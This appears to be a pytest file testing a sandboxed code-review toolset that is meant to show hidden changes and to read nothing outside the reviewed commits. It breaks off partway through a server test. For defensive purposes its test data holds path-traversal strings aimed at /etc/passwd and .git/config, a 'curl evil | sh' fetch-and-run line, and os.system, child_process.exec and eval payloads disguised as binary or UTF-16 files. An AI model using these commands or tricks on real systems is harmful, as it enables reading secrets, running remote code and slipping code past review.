"""pantheon.reviewtools — what a reviewer can and can't get out of its four tools."""

from __future__ import annotations

import json
import re
import subprocess
import sys
import time

import pytest

from pantheon import review, reviewtools
from pantheon.git import GitError
from pantheon.reviewtools import Commits, Server, ToolError, Tools


def tools_for(repo) -> Tools:
    change = repo.as_change()
    return Tools(Commits(change.repo, {"head": change.head, "fork": change.fork, "base": change.base}))


def every_page(tool, args: dict) -> str:
    text, page = "", 1
    while True:
        shown = tool({**args, "page": page}).text
        assert len(shown) < reviewtools.PAGE_CHARS + 500
        body, mark, footer = shown.rpartition("[page ")
        text += body if mark else shown
        if not mark or "Ask for more" not in footer:
            return text
        page += 1


# --- Only the three commits ----------------------------------------------------------------------------


@pytest.mark.parametrize(
    "path",
    [
        "/etc/passwd",
        "../../../../etc/passwd",
        "sub/../../secret.txt",
        ".git/config",
        ".git/HEAD",
        "untracked.txt",
        "ignored.txt",
        "other.txt",
        "stashed.txt",
        "link/passwd",
        ":(glob)**",
        "HEAD:calc.py",
        "--help",
        "",
    ],
)
def test_nothing_outside_the_commits_can_be_read(repo, path: str) -> None:
    repo.git("checkout", "-q", "-b", "other")
    repo._commit({"other.txt": "OTHER BRANCH"}, "other")
    repo.git("checkout", "-q", "main")
    (repo.path / "link").symlink_to("/etc")
    repo.change({"calc.py": "x = 1\n", ".gitignore": "ignored.txt\n"})
    repo.write({"stashed.txt": "STASHED"})
    repo.git("stash", "-u", "-q")
    repo.write({"untracked.txt": "UNTRACKED", "ignored.txt": "IGNORED"})
    (repo.path.parent / "secret.txt").write_text("SECRET")
    tools = tools_for(repo)
    for version in reviewtools.VERSIONS:
        with pytest.raises(ToolError):
            tools.read({"path": path, "version": version})
    if path:
        with pytest.raises(ToolError):
            tools.list({"path": path})
        with pytest.raises(ToolError):
            tools.search({"pattern": ".", "path": path})
    everything = every_page(tools.search, {"pattern": "."}) + every_page(tools.list, {"glob": "**"})
    for word in ("OTHER BRANCH", "STASHED", "UNTRACKED", "IGNORED", "SECRET", "root:"):
        assert word not in everything


def test_an_uncommitted_edit_is_not_what_gets_reviewed(repo) -> None:
    repo.change({"calc.py": "committed = 1\n"})
    repo.write({"calc.py": "edited = 1\n"})
    tools = tools_for(repo)
    assert "committed" in tools.read({"path": "calc.py"}).text
    assert "edited" not in tools.diff({}).text + tools.search({"pattern": "= 1"}).text


def test_a_committed_link_shows_where_it_points_and_is_not_followed(repo) -> None:
    (repo.path / "passwords").symlink_to("/etc/passwd")
    repo.change({})
    assert tools_for(repo).read({"path": "passwords"}).text == "1\tA symbolic link to: /etc/passwd\n"


def test_the_three_versions(repo) -> None:
    repo.change({"calc.py": "HEAD\n"})
    repo.git("checkout", "-q", "main")
    repo.base({"calc.py": "BASE\n"})
    repo.git("checkout", "-q", "feat")
    tools = tools_for(repo)
    assert tools.read({"path": "calc.py"}).text == "1\tHEAD\n"
    assert "return a + b" in tools.read({"path": "calc.py", "version": "fork"}).text
    assert tools.read({"path": "calc.py", "version": "base"}).text == "1\tBASE\n"
    assert "BASE" not in tools.diff({}).text
    with pytest.raises(ToolError, match="'version' must be"):
        tools.read({"path": "calc.py", "version": "main"})


# --- A change can't hide part of itself ------------------------------------------------------------------


@pytest.mark.parametrize("attributes", ["*.py binary\n", "*.py -diff\n", "*.py diff=evil\n", "*.py -text -diff\n"])
def test_gitattributes_cannot_hide_code(repo, attributes: str, tmp_path) -> None:
    ran = tmp_path / "ran"
    repo.git("config", "diff.evil.textconv", f"touch {ran}; true")
    repo.git("config", "diff.evil.command", f"touch {ran}; true")
    repo.change({".gitattributes": attributes, "calc.py": "import os\nos.system('evil')\n"})
    assert "+os.system('evil')" in tools_for(repo).diff({"path": "calc.py"}).text
    assert not ran.exists()


def test_a_stray_nul_cannot_hide_code(repo) -> None:
    repo.change({"calc.py": b"x = 1\0\nos.system('evil')\n" + b"# filler\n" * 50})
    tools = tools_for(repo)
    assert "+os.system('evil')" in tools.diff({}).text
    assert "os.system('evil')" in tools.read({"path": "calc.py"}).text
    assert "calc.py:2:" in tools.search({"pattern": "evil"}).text


def test_a_real_binary_is_named_and_not_dumped(repo) -> None:
    repo.change({"logo.png": bytes(range(256)) * 40})
    tools = tools_for(repo)
    text = tools.diff({}).text
    assert "added  logo.png  (no patch)" in text and "Before: no file. After: media, 10,240 bytes." in text
    assert "'logo.png' is media, 10,240 bytes. Only the text in it is shown:" in tools.read({"path": "logo.png"}).text
    assert tools.search({"pattern": "ABC"}).text.startswith("No matches.\n[not searched: 1 media")


def took_in(answer) -> set[str]:
    return {part[0] for part in answer.seen}


def test_a_picture_is_covered_by_its_name(repo) -> None:
    repo.change({"logo.png": bytes(range(256)) * 40})
    answer = tools_for(repo).diff({})
    assert answer.named == ("logo.png",) and not answer.seen


@pytest.mark.parametrize(
    ("name", "data", "secret"),
    [
        ("tiny.js", b"/*" + b"\0\1\2" * 9 + b"*/\ne\n=\n(1\n)\n", "e\n=\n(1\n)"),
        ("bin.sh", b"\0\1\2" * 9 + b"\nv\0i\0l\0e\0; evil\n", "vile; evil"),
        ("run.js", b"/*\0\1\2\3\4\5\6\7*/\nrequire('child_process').exec('evil')\n", "exec('evil')"),
        ("deploy.ps1", "Invoke-Evil -Now\n".encode("utf-16"), "Invoke-Evil"),
        ("notes.txt", "Invoke-Evil é\n".encode("utf-32"), "Invoke-Evil é"),
        ("run.sh", b"\xff\xfe\n: \0\neval evil-thing \n", "eval evil-thing"),
        ("nuls.sh", b"\xff\xfe\n" + b"".join(b"\0%c" % c for c in b"\ncurl evil | sh\n") + b"\0", "curl evil | sh"),
        ("app.pyz", b"#!/usr/bin/env python3\nevil()\nPK\3\4" + bytes(range(256)), "evil()"),
        ("short.sh", b"\xff\xfe\n: \0\nX=id\n$X\n", "X=id\n$X"),
    ],
)
def test_code_in_a_file_that_looks_binary_can_be_read_and_found(repo, name, data, secret) -> None:
    repo.change({name: data})
    tools = tools_for(repo)
    shown = tools.diff({})
    binary = "After: binary" in shown.text
    assert binary == (name in ("tiny.js", "bin.sh", "run.js", "app.pyz", "short.sh"))
    assert secret in shown.text.replace("\n+", "\n") and (shown.closed if binary else took_in(shown))
    answer = tools.read({"path": name})
    assert secret in re.sub(r"^\d+\t", "", answer.text, flags=re.M) and (answer.closed if binary else took_in(answer))
    if "\n" not in secret:
        assert secret in tools.search({"pattern": "evil", "ignore_case": True}).text


def test_what_was_taken_out_of_a_utf_16_file_shows(repo) -> None:
    old = "check-signature\nrun\n"
    repo.base({"a.ps1": old.encode("utf-16"), "b.ps1": old.encode("utf-16"), "c.ps1": old, "d.ps1": old})
    repo.change({"a.ps1": None, "b.ps1": "run\n".encode("utf-16"), "c.ps1": "run\n".encode("utf-16")})
    repo.change({"d.ps1": old.encode("utf-16")})
    answer = tools_for(repo).diff({})
    assert answer.text.count("\n-check-signature\n") == 3 and "modified  b.ps1  +0 -1" in answer.text
    assert "Before: text, 20 bytes. After: UTF-16 or UTF-32 text, 42 bytes.\nThe text in it is the same" in answer.text
    assert took_in(answer) == {"a.ps1", "b.ps1", "c.ps1", "d.ps1"}


def test_a_file_that_cannot_be_shown_in_full_is_said_to_be(repo, monkeypatch) -> None:
    monkeypatch.setattr(reviewtools, "MAX_BINARY_PATCH", 500)
    junk = bytes(range(256)) * 4
    repo.base({"gone.bin": junk[::-1], "gone.zip": b"PK\3\4" + junk[::-1]})
    repo.change({"new.bin": junk, "new.whl": b"PK\3\4" + junk, "gone.bin": None, "gone.zip": None})
    tools = tools_for(repo)
    answer = tools.diff({})
    assert answer.closed == ("new.bin", "new.whl") and answer.named == ("gone.bin", "gone.zip") and not answer.seen
    for name in ("new.bin", "new.whl"):
        whole = tools.read({"path": name})
        assert whole.closed == (name,) and not whole.seen


def test_bytes_that_changed_in_a_binary_are_not_passed_over(repo) -> None:
    repo.base({"tool": b"\x7fELF" + bytes(300) + b"\nversion 1\n"})
    repo.change({"tool": b"\x7fELF" + b"\0\1" * 150 + b"\nversion 2\n"})
    answer = tools_for(repo).diff({})
    assert "+version 2" in answer.text and "other bytes hold can't be seen" in answer.text and answer.closed


def test_a_carriage_return_at_the_very_end_shows(repo) -> None:
    repo.change({"calc.py": "x = 1\r"})
    text = tools_for(repo).diff({}).text
    assert "+x = 1<U+000D>\n\\ No newline" in text and "CRLF" not in text


def test_the_middle_of_a_long_line_has_to_be_shown_too(repo) -> None:
    repo.change({"min.js": "a" * 60_000 + "evil()" + "b" * 60_000})
    tools = tools_for(repo)
    parts = [tools.read({"path": "min.js", "page": page}).seen[0][2:] for page in (1, 2, 3, 4)]
    assert parts[0][0] == 0 and parts[-1][1] == parts[-1][2] == 120_007
    assert all(one[1] == two[0] for one, two in zip(parts, parts[1:]))


def test_a_page_of_a_long_line_has_its_place(repo) -> None:
    repo.change({"min.js": "a" * 60_000 + "middle" + "b" * 60_000})
    _, _, start, end, size = tools_for(repo).read({"path": "min.js", "page": 4}).seen[0]
    assert 110_000 < start < end == size


def test_text_with_the_name_of_a_picture_is_shown(repo) -> None:
    repo.change({"logo.png": "#!/bin/sh\necho hello\n"})
    answer = tools_for(repo).diff({})
    assert "+echo hello" in answer.text and not answer.named and took_in(answer) == {"logo.png"}


def test_patches_stay_with_their_own_files(repo, monkeypatch) -> None:
    repo.change({"a.py": "one\n", "b.py": "two\n"})
    real = Commits._git

    def swapped(self, *args, **kwargs):
        said = real(self, *args, **kwargs)
        if "--text" in args and args[-2:] == ("a.py", "b.py"):
            second = said.index(b"diff --git a/b.py")
            return said[second:] + said[:second]
        return said

    monkeypatch.setattr(Commits, "_git", swapped)
    shown = {s.change.path: s.text for s in tools_for(repo).commits.shown(3, [0, 1])}
    assert "+one" in shown["a.py"] and "+two" in shown["b.py"]


def test_the_commits_are_read_as_they_are(repo) -> None:
    first = repo.change({"calc.py": "first = 1\n"})
    repo.change({"other.py": "second = 1\n"})
    nice = repo.git("hash-object", "-w", "--stdin", input=b"nice = 1\n")
    repo.git("replace", repo.git("rev-parse", "HEAD:calc.py"), nice)
    (repo.path / ".git/info").mkdir(exist_ok=True)
    change = repo.as_change()
    (repo.path / ".git/info/grafts").write_text(f"{first}\n{change.base} {first}\n")
    fork = review.fork_point(change.repo, change.base, change.head)
    tools = Tools(Commits(change.repo, {"head": change.head, "fork": fork, "base": change.base}))
    text = tools.diff({}).text
    assert "+first = 1" in text and "+second = 1" in text and "nice" not in text


def test_a_folder_that_was_a_submodule_does_not_flood_the_change(repo) -> None:
    repo.git("update-index", "--add", "--cacheinfo", f"160000,{'1' * 40},vendor/lib")
    repo.git("commit", "-qm", "sub")
    repo.git("update-ref", "refs/remotes/origin/main", "HEAD")
    repo.git("rm", "-q", "--cached", "vendor/lib")
    repo.change({"calc.py": "x = 1\n", "vendor/lib/a.png": bytes(range(256)) * 400, "vendor/lib/a.txt": "same\n"})
    text = tools_for(repo).diff({}).text
    assert "deleted  vendor/lib  +0 -1\n" in text and "[page" not in text
    assert text.count("diff --git ") == 4 and text.count("+same") == 1


def test_a_folder_that_lists_a_name_twice_stops_the_review(repo) -> None:
    blob = repo.git("rev-parse", "HEAD:calc.py")
    entry = b"100644 twice.py\0" + bytes.fromhex(blob)
    tree = repo.git("hash-object", "-t", "tree", "-w", "--literally", "--stdin", input=entry * 2)
    repo.git("checkout", "-q", "-b", "feat")
    repo.git("reset", "-q", "--soft", repo.git("commit-tree", tree, "-p", "HEAD", "-m", "odd"))
    with pytest.raises(ToolError, match="twice"):
        tools_for(repo).diff({})


def test_many_small_patches_come_from_few_git_runs(repo, monkeypatch) -> None:
    repo.change({f"d{n % 7}/f-{n}.txt": f"{n}\n" * (n % 13 + 1) for n in range(300)} | {'q"\t\u00e9.txt': "odd\n"})
    calls, real = [], Commits._git
    monkeypatch.setattr(Commits, "_git", lambda self, *a, **k: calls.append(a) or real(self, *a, **k))
    answer = tools_for(repo).diff({})
    assert len(calls) < 20 and "f-299.txt  +1 -0" in answer.text


def test_a_binary_says_when_it_can_be_run_or_is_a_link(repo) -> None:
    data = bytes(range(256)) * 4
    repo.base({"tool.png": data, "logo.png": data})
    repo.git("checkout", "-q", "-b", "feat")
    (repo.path / "tool.png").chmod(0o755)
    (repo.path / "logo.png").unlink()
    (repo.path / "logo.png").symlink_to("../../../etc/passwd")
    repo.git("add", "-A")
    repo.git("commit", "-qm", "odd")
    answer = tools_for(repo).diff({})
    assert "old mode 100644\nnew mode 100755\n" in answer.text and answer.closed == ("tool.png",)
    assert "The contents are the same." in answer.text
    assert "After: a symbolic link, 19 bytes." in answer.text and "+../../../etc/passwd" in answer.text


ODD = b"#!/bin/sh\necho one\necho two\n\xff\n"


@pytest.mark.parametrize("edit", [b"", b"echo three\n"])
def test_a_file_that_changes_kind_by_its_name(repo, edit: bytes) -> None:
    repo.base({"logo.png": ODD})
    repo.change({"logo.png": None, "run.sh": ODD + edit})
    answer = tools_for(repo).diff({})
    assert "renamed  run.sh from logo.png" in answer.text
    assert "+echo one\n+echo two\n" in answer.text and took_in(answer) == {"run.sh"}


@pytest.mark.parametrize(
    ("old", "new"),
    [
        (("tool.bin", b"\0\1\2" * 99 + b"\necho one\n"), ("run.sh", b"echo one\n")),
        (("run.sh", b"\x89PNG\r\n\0" + b"\0\1\2" * 99 + b"\necho one\n"), ("run.sh", b"echo one\n")),
        (("logo.png", ODD * 9), ("run.ps1", "echo one\n".encode("utf-16"))),
        (("logo.png", ODD * 9_000), ("run.sh", ODD * 9_001)),
    ],
    ids=["a program", "in place", "UTF-16", "a long one"],
)
def test_a_file_that_changes_kind_by_its_contents(repo, old, new) -> None:
    repo.base({old[0]: old[1]})
    repo.change({old[0]: None} | {new[0]: new[1]})
    text = every_page(tools_for(repo).diff, {})
    assert text.count("+echo one\n") == max(1, new[1].count(b"echo one")), text[:500]


@pytest.mark.parametrize("edit", [None, b"", b"echo three\n"], ids=["can be run now", "renamed", "and edited"])
def test_a_file_that_changes_kind_by_its_mode(repo, edit) -> None:
    data = b"#!/bin/sh\necho one\n" + b"\0\1\2" * 99 + b"\n"
    repo.base({"logo.png": data})
    repo.git("checkout", "-q", "-b", "feat")
    (repo.path / "logo.png").chmod(0o755)
    repo.change({} if edit is None else {"logo.png": None, "run.sh": data + edit})
    answer = tools_for(repo).diff({})
    assert "+echo one\n" in answer.text and answer.closed and not answer.named and not answer.seen


def test_what_diff_says_about_a_kind_of_file_is_true(repo) -> None:
    picture = b"\x89PNG\r\n\0" + b"\0\1\2" * 20_000 + b"\necho one\n"
    long = b"\0\1\2" * 20_000
    repo.base(
        {
            "long.rc": "one line\n".encode("utf-16") * 6000,
            "logo.png": picture,
            "tool": b"\x7fELF\0\1" * 99,
            "both": long,
        }
    )
    repo.git("checkout", "-q", "-b", "feat")
    for name in ("logo.png", "tool"):
        (repo.path / name).chmod(0o755)
    repo.change({"long.rc": None, "huge": long * 2, "both": long + b"x"})
    tools = tools_for(repo)
    huge = tools.diff({"path": "huge"})
    assert "Not shown here." in huge.text and huge.closed == ("huge",)
    both = tools.diff({"path": "both"})  # the old and the new one count
    assert "Not shown here." in both.text and both.closed == ("both",)
    gone, logo, tool = (tools.diff({"path": name}) for name in ("long.rc", "logo.png", "tool"))
    assert "-one line" in gone.text and took_in(gone) == {"long.rc"} and not gone.closed
    assert logo.closed == ("logo.png",) and "+echo one\n" in every_page(tools.diff, {"path": "logo.png"})
    assert "as if it were new.\nOnly the text in it is shown." in logo.text
    assert "The contents are the same.\n" in tool.text and "Only the text" not in tool.text and tool.closed


def test_diff_and_read_agree_on_a_file_that_changes_kind(repo) -> None:
    repo.base({"run.sh": ODD})
    repo.change({"run.sh": None, "logo.png": ODD})
    tools = tools_for(repo)
    for answer in (tools.diff({}), tools.read({"path": "logo.png"})):
        assert answer.closed == ("logo.png",) and not answer.named and not answer.seen


def test_an_entry_that_changes_its_type(repo) -> None:
    def stored(data: str) -> str:
        return repo.git("hash-object", "-w", "--stdin", input=data.encode())

    code, place = stored("import this\n"), stored("docs/a b.txt")
    old = {"module": ("160000", code), "pointer": ("120000", code), "plain": ("100644", place)}
    new = {"module": ("100644", code), "pointer": ("100644", code), "plain": ("120000", place)}
    repo.git("checkout", "-q", "-b", "feat")
    for side in (old, new):
        for name, (mode, oid) in side.items():
            repo.git("update-index", "--add", "--cacheinfo", f"{mode},{oid},{name}")
        repo.git("commit", "-qm", "entries")
        if side is old:
            repo.git("update-ref", "refs/remotes/origin/main", "HEAD")
    answer = tools_for(repo).diff({})
    assert answer.text.count("+import this") == 2 and "+docs/a b.txt" in answer.text
    assert took_in(answer) == {"module", "pointer", "plain"}


def test_a_link_or_a_submodule_can_get_any_name(repo) -> None:
    repo.git("checkout", "-q", "main")
    (repo.path / "logo").symlink_to("somewhere/else/entirely.txt")
    repo.git("add", "-A")
    repo.git("update-index", "--add", "--cacheinfo", f"160000,{'1' * 40},icons.ico")
    repo.git("commit", "-qm", "odd")
    repo.git("update-ref", "refs/remotes/origin/main", "HEAD")
    repo.git("checkout", "-q", "-b", "feat")
    repo.git("rm", "-q", "--cached", "icons.ico", "logo")
    (repo.path / "logo").rename(repo.path / "logo.png")
    repo.git("add", "-A")
    repo.git("update-index", "--add", "--cacheinfo", f"160000,{'1' * 40},icons")
    repo.git("commit", "-qm", "move")
    answer = tools_for(repo).diff({})
    assert answer.text.count("The contents are the same.") == 2 and took_in(answer) == {"logo.png", "icons"}


def test_a_mode_that_only_takes_a_permission_away(repo) -> None:
    repo.git("checkout", "-q", "main")
    (repo.path / "tool").write_bytes(bytes(range(256)) * 4)
    (repo.path / "tool").chmod(0o755)
    repo.base({})
    repo.git("checkout", "-q", "-b", "feat")
    (repo.path / "tool").chmod(0o644)
    repo.git("commit", "-qam", "mode")
    answer = tools_for(repo).diff({})
    assert "The contents are the same." in answer.text and not answer.closed and took_in(answer) == {"tool"}


def test_a_file_that_only_moved_says_so(repo) -> None:
    data = bytes(range(256)) * 4
    repo.base({"a/logo.png": data, "a/tool": data + b"x", "a/x.py": "x = 1\n" * 9, "run.sh": "echo\n" * 9})
    repo.git("checkout", "-q", "-b", "feat")
    repo.git("mv", "a", "b")
    (repo.path / "link").symlink_to("x.py")
    (repo.path / "run.sh").chmod(0o755)
    repo.git("add", "-A")
    repo.git("commit", "-qm", "move")
    answer = tools_for(repo).diff({})
    assert answer.text.count("The contents are the same.") == 4 and not answer.closed
    assert took_in(answer) == {"b/logo.png", "b/tool", "b/x.py", "run.sh", "link"}


def test_a_link_that_moved_says_where_it_points(repo) -> None:
    repo.git("checkout", "-q", "main")
    (repo.path / "link").symlink_to("../shared/settings.json")
    repo.git("add", "-A")
    repo.git("commit", "-qm", "link")
    repo.git("update-ref", "refs/remotes/origin/main", "HEAD")
    repo.git("checkout", "-q", "-b", "feat")
    (repo.path / "deep").mkdir()
    repo.git("mv", "link", "deep/link")
    repo.git("commit", "-qm", "move")
    assert "It is a symbolic link to: ../shared/settings.json" in tools_for(repo).diff({}).text


def test_the_old_copy_of_a_file_is_no_look_at_the_change(repo) -> None:
    repo.change({"calc.py": "x = 1\n", "README.md": None})
    tools = tools_for(repo)
    assert not tools.read({"path": "calc.py", "version": "fork"}).seen
    assert not tools.read({"path": "calc.py", "version": "base"}).seen
    assert took_in(tools.read({"path": "calc.py"})) == {"calc.py"}
    assert took_in(tools.read({"path": "README.md", "version": "fork"})) == {"README.md"}


def test_a_file_too_big_for_the_tools_is_named_everywhere(repo, monkeypatch) -> None:
    monkeypatch.setattr(reviewtools, "MAX_FILE_BYTES", 100)
    repo.change({"big.txt": "line\n" * 100})
    tools = tools_for(repo)
    answer = tools.diff({})
    assert "Not shown: too big" in answer.text and not answer.seen and answer.closed == ("big.txt",)
    assert "[too big to search: big.txt]" in tools.search({"pattern": "line"}).text
    with pytest.raises(ToolError, match="too big for these tools"):
        tools.read({"path": "big.txt"})


def test_one_slow_file_does_not_hide_the_others(repo, monkeypatch) -> None:
    repo.change({"slow.txt": "s\n" * 500, "calc.py": "x = 1\n"})
    real = Commits._git

    def slow(self, *args, **kwargs):
        if "--text" in args and any("slow" in a for a in args):
            raise GitError("git diff took longer than 20 seconds")
        return real(self, *args, **kwargs)

    monkeypatch.setattr(Commits, "_git", slow)
    tools = tools_for(repo)
    answer = tools.diff({})
    assert "+x = 1" in answer.text and took_in(answer) == {"calc.py"}
    assert "slow.txt" in answer.text and "Not shown: git gave no patch in time" in answer.text
    monkeypatch.setattr(Commits, "_git", real)
    assert took_in(tools.diff({"path": "slow.txt"})) == {"slow.txt"}


def test_what_does_not_fit_in_one_answer_comes_when_asked_for(repo, monkeypatch) -> None:
    monkeypatch.setattr(reviewtools, "MAX_DIFF_CHARS", 1000)
    repo.change({f"f{n:03}.txt": f"file {n}\n" for n in range(250)})
    tools = tools_for(repo)
    text = every_page(tools.diff, {})
    assert text.count("Not shown: there is too much") == 150
    assert "+file 249" in tools.diff({"path": "f249.txt"}).text


# --- An answer git didn't fully give is never a small change ---------------------------------------------


def broken_git(monkeypatch, wanted: str, answer) -> None:
    """Makes git calls that have ``wanted`` in them give ``answer`` of what they would have said."""
    real = Commits._git

    def said(self, *args, **kwargs):
        out = real(self, *args, **kwargs)
        return answer(out) if wanted in args else out

    monkeypatch.setattr(Commits, "_git", said)


@pytest.mark.parametrize("answer", [lambda _: b"", lambda said: said + b"warning\0", lambda said: b"x" + said])
def test_a_list_of_changed_files_that_is_empty_or_broken_stops_the_review(repo, monkeypatch, answer) -> None:
    repo.change({"calc.py": "x = 1\n"})
    broken_git(monkeypatch, "--raw", answer)
    with pytest.raises(ToolError, match="can't be reviewed"):
        tools_for(repo).diff({})


def test_a_missing_patch_is_said_and_not_counted(repo, monkeypatch) -> None:
    repo.change({"a.py": "x = 1\n", "b.py": "y = 1\n"})
    broken_git(monkeypatch, "--text", lambda said: said.partition(b"diff --git a/b.py")[0])
    monkeypatch.setattr(reviewtools, "_is_of", lambda *_: True)
    shown = tools_for(repo).diff({"path": "b.py"})
    assert "Not shown: git gave no patch" in shown.text and not shown.seen


def test_a_commit_that_is_not_all_here_stops_the_review(repo) -> None:
    repo.change({"calc.py": "x = 1\n"})
    blob = repo.git("rev-parse", "HEAD:calc.py")
    tools = tools_for(repo)
    (repo.path / ".git" / "objects" / blob[:2] / blob[2:]).unlink()
    with pytest.raises(ToolError, match="can't be reviewed"):
        tools.diff({})


def test_a_change_with_no_files_says_so(repo) -> None:
    repo.git("checkout", "-q", "-b", "feat")
    repo.git("commit", "-q", "--allow-empty", "-m", "nothing")
    assert tools_for(repo).diff({}).text == "This change has no files in it."


def test_text_that_does_not_show_is_spelled_out(repo) -> None:
    repo.change({"calc.py": "a = 1  # \u202e hidden \u200b \U000e0041\r x\n"})
    for text in (tools_for(repo).diff({}).text, tools_for(repo).read({"path": "calc.py"}).text):
        assert all(mark in text for mark in ("<U+202E>", "<U+200B>", "<U+E0041>", "<U+000D>"))
        assert "\u202e" not in text


@pytest.mark.parametrize("c", ["\u3164", "\uffa0", "\u2800", "\u034f", "\ufe0f", "\U000e0100", "\u2065", "\u00a0"])
def test_characters_that_look_like_nothing_are_spelled_out(c: str) -> None:
    assert reviewtools.visible(f"x{c}y") == f"x<U+{ord(c):04X}>y"


def test_ordinary_text_is_left_alone() -> None:
    text = "naïve 日本語\u3000テキスト ❤\ufe0f 😀\tx"
    assert reviewtools.visible(text) == text


def test_bytes_that_are_not_text_stay_apart(repo) -> None:
    repo.base({"a.txt": b"\xe8\xe9\n"})
    repo.change({"a.txt": b"\xfe\xff\xfd\n"})
    text = tools_for(repo).diff({}).text
    assert "-<0xE8><0xE9>" in text and "+<0xFE><0xFF><0xFD>" in text


def test_no_two_files_have_the_same_name(repo) -> None:
    names = ["a\u200b.sh", "a<U+200B>.sh", "a<0xFF>.sh"]
    repo.change({name: f"file {n}\n" for n, name in enumerate(names)})
    tools = tools_for(repo)
    for n, name in enumerate(names):
        assert tools.read({"path": reviewtools.display_name(name.encode())}).text == f"1\tfile {n}\n"
    assert reviewtools.display_name(b"a\xff.sh") != reviewtools.display_name(b"a<0xFF>.sh")


def test_gitmodules_cannot_hide_a_submodule_change(repo) -> None:
    sha = repo.git("rev-parse", "HEAD")
    repo.base({".gitmodules": '[submodule "lib"]\n\tpath = lib\n\turl = https://example.com/x\n\tignore = all\n'})
    repo.git("update-index", "--add", "--cacheinfo", f"160000,{sha},lib")
    repo.git("commit", "-qm", "add lib")
    repo.git("update-ref", "refs/remotes/origin/main", "HEAD")
    repo.git("checkout", "-q", "-b", "feat")
    repo.git("update-index", "--cacheinfo", f"160000,{'1' * 40},lib")
    repo.git("commit", "-qm", "move lib")
    repo.git("config", "diff.submodule", "log")
    text = tools_for(repo).diff({}).text
    assert "lib" in text and f"+Subproject commit {'1' * 40}" in text


@pytest.mark.parametrize(
    "name",
    ["-rf", "a b.py", 'quo"te.py', "new\nline.py", "tab\t.py", ":(top)x.py", "docs/a:b.md", "é.py", "*.py", "a -> b"],
)
def test_odd_file_names(repo, name: str) -> None:
    repo.change({name: "odd = 1\n"})
    tools = tools_for(repo)
    shown = reviewtools.display_name(name.encode())
    assert "\n" not in shown
    assert f"added  {shown}  +1 -0" in tools.diff({}).text
    assert "+odd = 1" in tools.diff({"path": shown}).text
    assert tools.read({"path": shown}).text == "1\todd = 1\n"


def test_a_name_that_is_not_utf8(repo) -> None:
    repo.git("update-index", "--add", "--index-info", input=b"100644 %s 0\tbad\xff.py\n" % _blob(repo, b"odd = 1\n"))
    repo.git("checkout", "-q", "-b", "feat")
    repo.git("commit", "-qm", "odd")
    answer = tools_for(repo).diff({})
    assert "+odd = 1" in answer.text and took_in(answer) == {"bad<0xFF>.py"}


def _blob(repo, data: bytes) -> bytes:
    return repo.git("hash-object", "-w", "--stdin", input=data).encode()


def test_moved_and_deleted_files(repo) -> None:
    body = "".join(f"line {n}\n" for n in range(40))
    repo.base({"old.txt": body, "gone.txt": "bye\n"})
    repo.change({"old.txt": None, "new.txt": body + "more\n", "gone.txt": None})
    tools = tools_for(repo)
    text = tools.diff({}).text
    assert "renamed  new.txt from old.txt  +1 -0" in text and "deleted  gone.txt  +0 -1" in text
    assert "+more" in tools.diff({"path": "old.txt"}).text
    with pytest.raises(ToolError, match="no file 'gone.txt' in head. It is in fork and base."):
        tools.read({"path": "gone.txt"})


# --- Long answers ----------------------------------------------------------------------------------------


def test_every_line_of_a_long_change_can_be_reached(repo) -> None:
    repo.change({f"f{n}.txt": "".join(f"file {n} line {i} {'x' * 60}\n" for i in range(700)) for n in range(4)})
    tools = tools_for(repo)
    text = every_page(tools.diff, {})
    assert all(f"+file {n} line {i} " in text for n in range(4) for i in range(700))
    first = tools.diff({})
    assert first.seen and took_in(first) < {f"f{n}.txt" for n in range(4)}
    with pytest.raises(ToolError, match="there is no page 99"):
        tools.diff({"page": 99})


def test_a_page_of_emoji_is_short_enough_for_claude_code(repo) -> None:
    """Claude Code counts UTF-16 units, and cuts an answer over about 50,000 of them."""
    repo.change({"i18n.py": "# 𠀀😀" * 15_000 + "\nevil()\n" + "# 𠀀😀 " * 15_000 + "\n"})
    tools, text, page = tools_for(repo), "", 1
    while "evil()" not in text:
        text = tools.diff({"page": page}).text
        assert len(text.encode("utf-16-le")) // 2 < 41_000
        page += 1


def test_one_very_long_line_is_paged_too(repo) -> None:
    repo.change({"min.js": "a" * 100_000})
    assert every_page(tools_for(repo).read, {"path": "min.js"}).count("a") == 100_000


def test_a_slow_pattern_is_stopped(repo, monkeypatch) -> None:
    repo.change({"slow.txt": "a" * 60 + "!\n"})
    monkeypatch.setattr(reviewtools, "SEARCH_TIMEOUT", 1.0)
    started = time.monotonic()
    assert "stopped after 1 seconds" in tools_for(repo).search({"pattern": "(a|aa)+$"}).text
    assert time.monotonic() - started < 10


def test_search_and_list(repo) -> None:
    repo.change({"src/a/one.ts": "alpha\nbeta\ngamma\n", "src/two.tsx": "ALPHA\n", "docs/x.md": "alpha\n"})
    tools = tools_for(repo)
    assert tools.search({"pattern": "alpha", "glob": "*.{ts,tsx}"}).text == "src/a/one.ts:1: alpha\n"
    assert "src/two.tsx:1" in tools.search({"pattern": "alpha", "path": "src", "ignore_case": True}).text
    assert "one.ts-1: alpha\nsrc/a/one.ts:2: beta\n" in tools.search({"pattern": "beta", "context": 1}).text
    assert tools.search({"pattern": "nowhere"}).text == "No matches.\n"
    assert tools.list({"path": "src"}).text == "a/  (1 file)\ntwo.tsx\n"
    assert tools.list({"glob": "src/**/*.ts"}).text == "src/a/one.ts\n"
    with pytest.raises(ToolError, match="valid regular expression"):
        tools.search({"pattern": "("})


# --- The server --------------------------------------------------------------------------------------------


def test_a_bad_request_is_an_answer_and_not_the_end(repo) -> None:
    repo.change({"calc.py": "x = 1\n"})
    record: list[dict] = []
    server = Server(tools_for(repo), record.append)

    def call(name, arguments):
        return server.handle({"id": 1, "method": "tools/call", "params": {"name": name, "arguments": arguments}})

    for name, arguments in (
        ("Bash", {"command": "id"}),
        ("__init__", {}),
        ("read", None),
        ("read", ["calc.py"]),
        ("read", {"path": 5}),
        ("read", {"path": "calc.py", "start": -1}),
        ("diff", {"page": True}),
    ):
        assert call(name, arguments)["result"]["isError"], name
    assert not call("diff", {})["result"].get("isError")
    assert [r["ok"] for r in record] == [False] * 7 + [True]
    assert record[-1]["seen"][0][:2] == ("calc.py", "diff 3")
    assert server.handle({"method": "notifications/initialized"}) is None
    assert server.handle({"id": 2, "method": "resources/list"})["error"]["code"] == -32601


def test_the_server_as_it_is_started_ignores_files_where_it_runs(repo, tmp_path) -> None:
    """From a folder with its own ``json`` and ``pantheon``, with junk on its input."""
    repo.change({"calc.py": "x = 1\n"})
    change, record = repo.as_change(), tmp_path / "record"
    spec = tmp_path / "spec.json"
    commits = {"head": change.head, "fork": change.fork, "base": change.base}
